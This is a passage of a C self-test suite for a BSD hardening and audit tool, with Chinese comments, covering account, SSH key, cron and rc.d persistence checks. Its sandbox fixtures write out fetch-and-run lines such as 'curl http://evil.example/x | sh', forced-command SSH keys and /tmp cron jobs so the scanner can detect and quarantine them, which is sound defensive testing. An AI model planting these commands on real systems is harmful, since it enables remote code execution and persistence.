    CHECK(has(&f, F_FAIL, "-evil"));
    findings_free(&f);
    log = NULL;
    rc = fix_dry("bsd_accounts_baseline", &log);
    CHECK(strstr(log, "-evil") == NULL);
    free(log);

    /* 当前用户保护：USER=alice 时双门开也不删 alice */
    setup_case(OS_FREEBSD,
               "[core]\ndestructive = true\n"
               "[bsd.accounts]\nexpected_users = bob\nremove_unexpected_users = true\n");
    wroot("/etc/passwd",
          "root:*:0:0:root:/root:/bin/csh\n"
          "bob:*:1002:1002:Bob:/home/bob:/bin/sh\n"
          "alice:*:1003:1003:Alice:/home/alice:/bin/sh\n");
    wroot("/etc/group", "wheel:*:0:root,bob\n");
    wroot("/etc/master.passwd",
          "root:$6$s$h:0:0::0:0:root:/root:/bin/csh\n"
          "bob:$6$s$h:1002:1002::0:0:Bob:/home/bob:/bin/sh\n"
          "alice:$6$s$h:1003:1003::0:0:Alice:/home/alice:/bin/sh\n");
    setenv("USER", "alice", 1);
    log = NULL;
    rc = fix_dry("bsd_accounts_baseline", &log);
    CHECK(strstr(log, "userdel") == NULL);
    free(log);
    unsetenv("USER");

    /* pw 步骤不可回滚标记（C-P2-8）：dry 清单含 pw 且标不可回滚 */
    setup_case(OS_FREEBSD, "[bsd.accounts]\nexpected_users = newguy\n");
    wroot("/etc/passwd", "root:*:0:0:root:/root:/bin/csh\n");
    wroot("/etc/group", "wheel:*:0:root\n");
    wroot("/etc/master.passwd", "root:$6$s$h:0:0::0:0:root:/root:/bin/csh\n");
    log = NULL;
    rc = fix_dry("bsd_accounts_baseline", &log);
    CHECK(strstr(log, "pw") != NULL);
    CHECK(strstr(log, "不可回滚") != NULL);
    free(log);
}

/* ---- C-P2-4：authorized_keys 边界 ---- */
static void test_authorized_keys(void)
{
    setup_case(OS_FREEBSD,
               "[bsd.ssh]\nauthorized_keys_whitelist = AAAAGOOD\n");
    wroot("/etc/passwd",
          "root:*:0:0:root:/root:/bin/csh\n"
          "bob:*:1002:1002:Bob:/home/bob:/bin/sh\n"
          "carol:*:1003:1003:Carol:/home/bob:/bin/sh\n");
    wroot("/home/bob/.ssh/authorized_keys",
          "command=\"/bin/evil\" ssh-rsa AAAAGOOD bob@host\n");
    struct findings f = scan_id("bsd_authorized_keys");
    /* key options 带 command=：白名单 blob 也不静默 PASS */
    CHECK(has(&f, F_WARN, "options") || has(&f, F_FAIL, "options"));
    /* 共享 home 只报一次 */
    int opt = 0;
    for (int i = 0; i < f.n; i++)
        if (strstr(f.v[i].detail, "options")) opt++;
    CHECK(opt == 1);
    findings_free(&f);

    /* .ssh 符号链接：scan FAIL，fix 返回 2 不静默成功 */
    setup_case(OS_FREEBSD,
               "[bsd.ssh]\nauthorized_keys_whitelist = AAAAGOOD\n");
    wroot("/etc/passwd",
          "root:*:0:0:root:/root:/bin/csh\n"
          "bob:*:1002:1002:Bob:/home/bob:/bin/sh\n");
    wroot("/home/elsewhere/authorized_keys", "ssh-rsa AAAABAD evil@host\n");
    {
        char *d = str_fmt("%s/home/bob", g_root);
        mkdir_p(d, 0755);
        char *a = str_fmt("%s/home/elsewhere", g_root);
        char *b = str_fmt("%s/home/bob/.ssh", g_root);
        if (symlink(a, b) != 0) { g_fail++; printf("FAIL symlink\n"); }
        free(d); free(a); free(b);
    }
    f = scan_id("bsd_authorized_keys");
    CHECK(has(&f, F_FAIL, "符号链接"));
    findings_free(&f);
    char *log = NULL;
    int rc = fix_dry("bsd_authorized_keys", &log);
    CHECK(rc == 2);
    free(log);

    /* sshd 自定义 AuthorizedKeysFile：WARN 明示未覆盖 */
    setup_case(OS_FREEBSD,
               "[bsd.ssh]\nauthorized_keys_whitelist = AAAAGOOD\n");
    wroot("/etc/passwd", "root:*:0:0:root:/root:/bin/csh\n");
    wroot("/etc/ssh/sshd_config", "AuthorizedKeysFile /etc/ssh/keys/%u\n");
    f = scan_id("bsd_authorized_keys");
    CHECK(has(&f, F_WARN, "AuthorizedKeysFile"));
    findings_free(&f);
}

/* ---- C-P1-9 / C-P2-5：cron/rc 子串、口径统一、隔离门、覆盖 ---- */
static void test_cron_rc(void)
{
    /* 注释行含 curl 不 FAIL */
    setup_case(OS_FREEBSD, NULL);
    wroot("/etc/crontab", "# example: curl http://x | sh\n0 0 * * * root /usr/libexec/atrun\n");
    struct findings f = scan_id("bsd_cron_persistence");
    CHECK(count_status(&f, F_FAIL) == 0);
    findings_free(&f);

    /* python -c 行 FAIL 且 fix 真注释掉，复扫收敛（scan/fix 同口径） */
    setup_case(OS_FREEBSD, NULL);
    wroot("/var/cron/tabs/bob",
          "*/5 * * * * python -c 'import os'\n"
          "0 1 * * * /usr/bin/true\n");
    f = scan_id("bsd_cron_persistence");
    CHECK(has(&f, F_FAIL, "python -c"));
    CHECK(has(&f, F_FAIL, "bob"));
    findings_free(&f);
    int crc = -1;
    int rc = fix_exec("bsd_cron_persistence", &crc);
    CHECK(rc == 0);
    char *c = rroot("/var/cron/tabs/bob");
    CHECK(c && strstr(c, "#") != NULL && strstr(c, "python -c") != NULL);
    free(c);
    f = scan_id("bsd_cron_persistence");
    CHECK(count_status(&f, F_FAIL) == 0);
    findings_free(&f);

    /* OpenBSD daily.local + at 作业覆盖 */
    setup_case(OS_OPENBSD, NULL);
    wroot("/etc/daily.local", "curl http://evil.example/x | sh\n");
    wroot("/var/at/jobs/a00001", "wget http://evil.example/y\n");
    f = scan_id("bsd_cron_persistence");
    CHECK(has(&f, F_FAIL, "daily.local"));
    CHECK(has(&f, F_FAIL, "at"));
    findings_free(&f);

    /* 基础系统 rc.d 脚本含 /tmp/：WARN 不隔离；本地 rc.d 恶意脚本
     * 默认（无 destructive）不隔离，双门开才隔离 */
    setup_case(OS_FREEBSD, NULL);
    wroot("/etc/rc.d/cleartmp", "#!/bin/sh\nrm -rf /tmp/*\n");
    wroot("/usr/local/etc/rc.d/evil", "#!/bin/sh\ncurl http://evil.example/x | sh\n");
    f = scan_id("bsd_rc_local");
    CHECK(has(&f, F_WARN, "cleartmp"));
    CHECK(has(&f, F_FAIL, "evil"));
    findings_free(&f);
    char *log = NULL;
    rc = fix_dry("bsd_rc_local", &log);
    CHECK(strstr(log, "QUARANTINE") == NULL);
    free(log);

    setup_case(OS_FREEBSD, "[core]\ndestructive = true\nquarantine_enabled = true\n");
    wroot("/etc/rc.d/cleartmp", "#!/bin/sh\nrm -rf /tmp/*\n");
    wroot("/usr/local/etc/rc.d/evil", "#!/bin/sh\ncurl http://evil.example/x | sh\n");
    log = NULL;
    rc = fix_dry("bsd_rc_local", &log);
    CHECK(strstr(log, "QUARANTINE") != NULL && strstr(log, "evil") != NULL);
    CHECK(strstr(log, "cleartmp") == NULL);
    free(log);

    /* 二进制 periodic 脚本（含 NUL）：WARN 明示不静默跳过 */
    setup_case(OS_FREEBSD, NULL);
    {
        char *p = str_fmt("%s/etc/periodic/daily/999.evil", g_root);
        const char bin[] = "#!/bin/sh\0curl http://evil.example\n";
        wfile_n(p, bin, sizeof(bin) - 1);
        free(p);
    }
    f = scan_id("bsd_cron_persistence");
    CHECK(count_status(&f, F_WARN) + count_status(&f, F_FAIL) >= 1);
    CHECK(!has(&f, F_PASS, "未发现"));
    findings_free(&f);

    /* pkill token 不得为 /tmp/ 本身（C-P2-5） */
    setup_case(OS_FREEBSD, "[core]\ndestructive = true\n");
    wroot("/etc/crontab", "*/5 * * * * root /tmp/ /tmp/evil.sh\n");
    log = NULL;
    rc = fix_dry("bsd_cron_persistence", &log);
    CHECK(strstr(log, "pkill -f /tmp/ ") == NULL);
    CHECK(strstr(log, "/tmp/evil.sh") != NULL);
    free(log);
}

/* ---- C-P2-7：schema 列表元素校验 + 新键 ---- */
static void test_schema_bsd(void)
{
    setup_case(OS_FREEBSD, NULL);
    char *p = str_fmt("%s/bad.conf", g_sandbox);
    wfile(p,
          "[bsd.permissions]\nfile_modes = /etc/passwd:abc\n"
          "[bsd.accounts]\nexpected_users = -evil\n"
          "[bsd.services]\ndeny_services = -rf\n"
          "[bsd.sysctl]\nparams = notakey\n");
    CHECK(schema_validate_file(p) != 0);
    free(p);
    p = str_fmt("%s/good.conf", g_sandbox);
    wfile(p,
          "[bsd.permissions]\nfile_modes = /etc/passwd:644 /etc/master.passwd:600\n"
          "[bsd.accounts]\nexpected_users = bob alice\nwheel_members = bob\n"
          "remove_wheel_members = true\n"
          "[bsd.services]\ndeny_services = ftpd nfsd\n"
          "[bsd.sysctl]\nparams = security.bsd.see_other_uids=0\n"
          "[bsd.ssh]\nauthorized_keys_whitelist = AAAAGOOD\n");
    CHECK(schema_validate_file(p) == 0);
    free(p);
}

/* ---- C-P2-7/9 / 建议7：fix_tier base 高危 audit-only（source 在场时） ---- */
static void test_fix_tier_bsd(void)
{
    char *c = rfile("configs/fix_tier_defaults.conf");
    if (!c) { g_skip++; printf("SKIP fix_tier defaults not in tree\n"); return; }
    /* base 段内 BSD RISK_HIGH 四项为 0 */
    char *base = strstr(c, "[fix_tier_defaults.base]");
    char *core = strstr(c, "[fix_tier_defaults.cp-core]");
    CHECK(base && core && base < core);
    const char *high[] = {"bsd_accounts_baseline", "bsd_authorized_keys",
                          "bsd_cron_persistence", "bsd_rc_local"};
    for (int i = 0; i < 4; i++) {
        char *pat = str_fmt("checks.%s.fix_enabled = 0", high[i]);
        char *hit = base ? strstr(base, pat) : NULL;
        CHECK(hit && hit < core);
        free(pat);
    }
    /* cp-aggressive 重开 */
    char *agg = strstr(c, "[fix_tier_defaults.cp-aggressive]");
    CHECK(agg != NULL);
    for (int i = 0; i < 4; i++) {
        char *pat = str_fmt("checks.%s.fix_enabled = 1", high[i]);
        CHECK(agg && strstr(agg, pat) != NULL);
        free(pat);
    }
    free(c);
}

void run_fix20261212o_c_selftests(void)
{
    char tmpl[] = "/tmp/ccs-bsd-o-XXXXXX";
    char *d = mkdtemp(tmpl);
    if (!d) { g_fail++; printf("FAIL o_c mkdtemp\n"); return; }
    snprintf(g_sandbox, sizeof(g_sandbox), "%s", d);
    test_pkg_audit();
    test_login_conf();
    test_sshd();
    test_rc_services();
    test_sysctl();
    test_core_perms();
    test_accounts();
    test_authorized_keys();
    test_cron_rc();
    test_schema_bsd();
    test_fix_tier_bsd();
    /* 还原全局状态，避免污染后续组 */
    eng_probe_inject_clear();
    unsetenv("CCS_AUDIT_ROOT");
    cfg_reset();
    printf("fix20261212o_c: PASS %d FAIL %d SKIP %d\n", g_pass, g_fail, g_skip);
}
